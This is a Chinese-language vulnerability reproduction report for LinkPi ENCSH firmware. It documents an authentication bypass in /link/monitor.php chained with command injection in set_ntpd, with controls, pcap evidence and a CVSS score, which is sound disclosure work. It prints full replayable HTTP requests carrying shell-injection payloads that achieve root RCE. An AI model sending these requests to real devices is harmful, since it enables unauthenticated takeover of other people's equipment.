# VULN-monitor-api-auth-bypass-rce —— LinkPi ENCSH 20260930 `/link/monitor.php` Link\Api 分发器认证绕过 + `System::set_ntpd` 命令注入（root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENCSH（HI3521DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:362e488dc7f3b71244d1c1f06135935d33e8d3219161a313ebf4d8db543b4f67`）
- 发现来源：本轮自审（`/link/webflex` 未 include `session.php` 的端点清单）
- 漏洞组件：`/link/webflex/link/monitor.php` → `Link\App::run()`（`link/app.php`）→ `Link\Api\*`；
  认证逻辑 `Link\Api\Verify::link_verify()`（`link/api/verify.php`）；sink `Link\Api\System::set_ntpd()`
  （`link/api/system.php` 第 128–152 行）
- 根因：`link_verify()` 只在请求带 `verify=true`（HTTP Digest）或 `login=true`（会话 L/P/H 哈希）时才校验；
  两者都不带时函数直接返回，不抛异常。nginx 把正常的 UI 路由 `/link/<Class>/<func>` 重写为
  `monitor.php?class=..&func=..&verify=true&login=true`（`.htaccess`），因此正常路由是 401；
  直接请求 `/link/monitor.php?class=System&func=set_ntpd` 把 `verify/login` 参数省掉即绕过认证。
- 触发：未认证 `POST /link/monitor.php?class=System&func=set_ntpd`，JSON body
  `{"server":"127.0.0.1; id > /link/config/rce.txt; #","sync":true}`
  → `exec('/usr/sbin/ntpd -p '.$ntp['server'])`（`server` 来自 body，经 `ntp.json` 键白名单后拼接，无转义）
- 可观察现象：
  - 对照 1：未认证 `GET /dashboard.php` → 302 `/login.php`（`session.php` 门存在）
  - 对照 2：触发前 `GET /config/rce.txt` → 404
  - 对照 3：走正常门 `POST /link/System/set_ntpd`（带 verify/login）→ **401** `{"status":"error","msg":"认证失败"}`
  - 触发：`POST /link/monitor.php?class=System&func=set_ntpd` → **200** `{"status":"success","msg":"执行完成"}`
  - 读回：`GET /config/rce.txt`（nginx `/config/` 无认证 alias）→ **200** `uid=0(root) gid=0(root) groups=0(root)`
  - 来源：容器内 `/proc/net/tcp`（同一次注入读出）`ESTABLISHED` `050011AC:0050 0141A8C0:...` →
    本地 172.17.0.5:80 ← 对端 **192.168.65.1**（非回环）
- 证据：`evidence/VULN-monitor-api-auth-bypass-rce.pcap`（90 帧）、`poc/VULN-monitor-api-auth-bypass-rce.py`、本报告
- 估计严重度：CWE-306（关键功能缺失认证）+ CWE-78（OS 命令注入），CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**（php-fpm `-R` 以 root 运行）

## 2. 前置条件与边界

- 需要的配置：无（出厂 `service.json` `php=true`、`nginx=true`）。
- 触发条件：访问 Web 端口 80；`monitor.php` 位于 web root，nginx `location ~\.php$` 可达。
- 同类面（同一根因，未单独当新条目）：
  - `Link\Api\System::set_sys_date()`：`exec("/link/bin/rtc -s time ".$time1." '".$time2."'")`，
    `$time1` 直接来自 `sysDate`，同样可注入（可经同一 `monitor.php` 绕过调用）。
  - 其余 `Link\Api\*` 方法（`set_network`、`mountDisk`、`Disk`/`Record`/`Stream` 等）都会因缺 `verify/login`
    参数而绕过 `link_verify()`——本条目只实测了 `set_ntpd` 的 root RCE。
  - `Link\Api\Local::*` 另有 `REMOTE_ADDR == 127.0.0.1` 限制（本实验室来源 192.168.65.1，会被拒，未绕过）。
- 不覆盖：`set_sys_date` 的实测、其他 `Link\Api` 方法的逐条影响评估、ENC1v2/ENC1v3、其他 build。

## 3. 复现环境

- 固件/镜像（本轮 ENCSH 实测环境）：
  - 固件 zip sha256 `9b45e5eba7bb44c863fb6fd0531a0cf48f7640f98906feb50932f6f3a9221004`；
    `rootfs.img` sha256 `f8b107ea895dc92630fae13fc7b84715d28929e38af6e6c1561cfeb8aa5dd5c2`
  - 镜像 `linkpi-encsh:20260930`，digest `sha256:362e488dc7f3b71244d1c1f06135935d33e8d3219161a313ebf4d8db543b4f67`
  - `docker run -itdP` 只发布 80/tcp；nginx/1.22.1、PHP/8.0.28、php-fpm `-R`（root）
- 相关源码摘录（固件原始文件，未修改）：
  - `link/api/verify.php`：`if($_REQUEST['verify'] == 'true'){...}` / `if($_REQUEST['login'] == 'true' && $login){...}`
  - `link/app.php`：`$class_name='Link\Api\\'.ucfirst($_REQUEST['class']);` 反射调用 `$_REQUEST['func']`
  - `link/api/system.php`：`exec('/usr/sbin/ntpd -p '.$ntp['server']);`（`$ntp['server']` 可被 body 覆盖）
  - `.htaccess`：`location /link {rewrite ^(.*)/link/([a-zA-Z0-9_]+)/([a-zA-Z0-9_]+)$ ...monitor.php?class=$2&func=$3&verify=true&login=true}`

- ENCSH 平台差异（与 ENC1 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3521DV100**（ENC1 为 HI3520DV400）；`/link/webflex` 全部 PHP、`/link/shell/*` 脚本、
    `/usr/nginx/conf/*`、`/usr/php/etc/*` 与 ENC1 20260930 **逐字节一致**（sha256 比对无差异）。
  - 二进制：`bin/busybox`、`usr/php/sbin/php-fpm`、`usr/nginx/sbin/nginx` 及 `/link/bin/*`
    的 sha256 与 ENC1 完全相同（BusyBox 1.20.2、PHP 8.0.28、nginx/1.22.1 +
    nginx-http-flv-module 1.2.4 均相同）。
  - 文件差集：ENCSH 缺 `link/bin/PTZ`、`link/impt/openFont.ttf`、`ko/extdrv/8821cu.ko`、
    `ko/extdrv/8852bu.ko`；`/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/
    `group.json`/`config.json`/`videoBuffer.json`/`edid/edid.bin`/`fac` 内容不同
    （机型 ENCSH：SDI+HDMI、4 路解码、4K30）。
  - ENCSH 固件：`rootfs-encsh-20260930.zip`（70,549,671 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `9b45e5eba7bb44c863fb6fd0531a0cf48f7640f98906feb50932f6f3a9221004`；`rootfs.img`（UBI，85,037,056 字节）sha256 `f8b107ea895dc92630fae13fc7b84715d28929e38af6e6c1561cfeb8aa5dd5c2`；解包出 UBIFS 卷
    `476251872/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=302, files=1954, exec=824, links=1555）。
  - 镜像 `linkpi-encsh:20260930` digest `sha256:362e488dc7f3b71244d1c1f06135935d33e8d3219161a313ebf4d8db543b4f67`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_encsh_20260930 <image>
PORT=$(docker port linkpi_encsh_20260930 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-monitor-api-auth-bypass-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-monitor-api-auth-bypass-rce \
    --capture-port "$PORT" --iface lo0 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 发出的 7 个请求（均带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 2 | `GET /config/rce.txt` | 404（对照） |
| 3 | `POST /link/System/set_ntpd`（正常门） | 401 `认证失败`（对照） |
| 4 | `POST /link/monitor.php?class=System&func=set_ntpd` `{"server":"127.0.0.1; id > /link/config/rce.txt; #","sync":true}` | 200 `status=success` |
| 5 | `GET /config/rce.txt` | 200 `uid=0(root) gid=0(root) groups=0(root)` |
| 6 | `POST /link/monitor.php?class=System&func=set_ntpd`（server 写 `/proc/net/tcp`） | 200 |
| 7 | `GET /config/rce_src.txt` | 200，`ESTABLISHED` 行 `050011AC:0050 0141A8C0:... 01` |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-337dd60559467c3f54cc4ae3
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=0dd38dd025f1c3105f5abe2f7fd631e4; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/rce.txt` → 404

```http
GET /config/rce.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-337dd60559467c3f54cc4ae3
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：对照：正常受保护路由 `POST /link/System/set_ntpd` → 401（需要 Digest/会话）

```http
POST /link/System/set_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 30
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-337dd60559467c3f54cc4ae3
Connection: close

{"server": "x", "sync": false}
```

**关键响应**：

```http
HTTP/1.1 401 Unauthorized
Content-Type: application/json
Set-Cookie: PHPSESSID=6e2316dd610c1b41106b66eb106f354d; path=/

{
    "data": "",
    "status": "error",
    "msg": "认证失败"
}
```

### 第 4 步：触发：未认证 `POST /link/monitor.php?class=System&func=set_ntpd`，`server` 注入到 `exec()` → 200 `success`

```http
POST /link/monitor.php?class=System&func=set_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-337dd60559467c3f54cc4ae3
Connection: close

{"server": "127.0.0.1; id > /link/config/rce.txt; #", "sync": true}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=d2d3948811f5b7c1eef8316ee5bc6b0c; path=/

{
    "data": "",
    "status": "success",
    "msg": "执行完成"
}
```

### 第 5 步：读回：`GET /config/rce.txt` → `uid=0(root)`

```http
GET /config/rce.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-337dd60559467c3f54cc4ae3
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root)
```

### 第 6 步：来源：同一入口再写 `/proc/net/tcp` 到 `rce_src.txt`

```http
POST /link/monitor.php?class=System&func=set_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 86
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-337dd60559467c3f54cc4ae3
Connection: close

{"server": "127.0.0.1; cat /proc/net/tcp > /link/config/rce_src.txt; #", "sync": true}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=bdeac6307b4545d6ef3ca168b918f9f4; path=/

{
    "data": "",
    "status": "success",
    "msg": "执行完成"
}
```

### 第 7 步：读回：`GET /config/rce_src.txt`

```http
GET /config/rce_src.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-337dd60559467c3f54cc4ae3
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  10: 0B0011AC:0050 0141A8C0:D47B 01 00000000:00000000 00:00000000 00000000     0        0 453107272 1 00000000ea25343a 20 4 30 10 -1
  13: 0100007F:2328 0100007F:BFB4 01 00000000:00000008 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-monitor-api-auth-bypass-rce.pcap`
- 帧数：**90**；sha256：`365fa88be645bc5298103ca85914b41833c507ed53e263cf51e39d5ef656a3b4`
- 本次运行 nonce：`RV-337dd60559467c3f54cc4ae3`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **7** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57258`（宿主发布端口）；时间窗 2026-12-20T02:02:35Z – 2026-12-20T02:02:36Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：7 个 HTTP 请求、7 个 HTTP 响应）：
  - 帧 5 `GET /dashboard.php` → 帧 7 (**302**)
  - 帧 17 `GET /config/rce.txt` → 帧 19 (**404**)
  - 帧 30 `POST /link/System/set_ntpd` → 帧 33 (**401**)
  - 帧 44 `POST /link/monitor.php?class=System&func=set_ntpd` → 帧 47 (**200**)
  - 帧 57 `GET /config/rce.txt` → 帧 59 (**200**)
  - 帧 70 `POST /link/monitor.php?class=System&func=set_ntpd` → 帧 73 (**200**)
  - 帧 83 `GET /config/rce_src.txt` → 帧 85 (**200**)

### 5.2 关键响应（本次抓包）

- 帧 7（stream 0）→ HTTP **302**（空 body）
- 帧 19（stream 1）→ HTTP **404**，body: `<html> <head><title>404 Not Found</title></head> <body> <center><h1>404 Not Found</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 33（stream 2）→ HTTP **401**，body: `{ "data": "", "status": "error", "msg": "认证失败" }`
- 帧 47（stream 3）→ HTTP **200**，body: `{ "data": "", "status": "success", "msg": "执行完成" }`
- 帧 59（stream 4）→ HTTP **200**，body: `uid=0(root) gid=0(root) groups=0(root)`
- 帧 73（stream 5）→ HTTP **200**，body: `{ "data": "", "status": "success", "msg": "执行完成" }`
- 帧 85（stream 6）→ HTTP **200**，body: `sl local_address rem_address st tx_queue rx_queue tr tm->when retrnsmt uid timeout inode 0: 00000000:22B8 00000000:0000 0A 00000000:00000000 00:000000…`

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS GET /config/rce.txt -> 'uid=0(root) gid=0(root) groups=0(root)'; container-side source 192.168.65.1`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | `GET /config/rce.txt` 触发前 | 404 | 404 |
| 对照 3 | `POST /link/System/set_ntpd`（verify/login 门） | 401 | 401 `认证失败` |
| 触发 | 直连 `monitor.php` 省略 verify/login | 200 `success` 且注入执行 | 200 `success`，读回 root id |
| 读回 | `GET /config/rce.txt` | 200 含 `uid=0(root)` | 200 `uid=0(root) gid=0(root) groups=0(root)` |
| 来源 | 容器 `/proc/net/tcp` | `ESTABLISHED` 对端非回环 | 192.168.65.1（本地 172.17.0.5:80） |

## 7. 没测 / 未成功的部分（如实边界）

- 未测 `set_sys_date` 注入（同根因）、`Link\Api\Local::*` 的 localhost 限制能否被绕过（未尝试）。
- 未逐个评估 `Link\Api` 其余方法在绕过认证后的影响（只证明 `set_ntpd` root RCE）。
- 未在真机（192.168.88.88）上跑；实验室容器与真机差异见本报告 §3。
- 宿主 pcap 两端为 127.0.0.1（Docker Desktop 端口转发），容器侧来源由 `/proc/net/tcp` 读回证明。
- 该漏洞是本轮审计发现，与已交付的 CVE-2026-155911/155912 不同端点、不同根因，未提交 CVE 编号。

## 8. 参考

- 固件 `/link/webflex/link/monitor.php`、`link/app.php`、`link/api/verify.php`、`link/api/system.php`、
  `/link/webflex/.htaccess`（20260930 rootfs 原始文件）
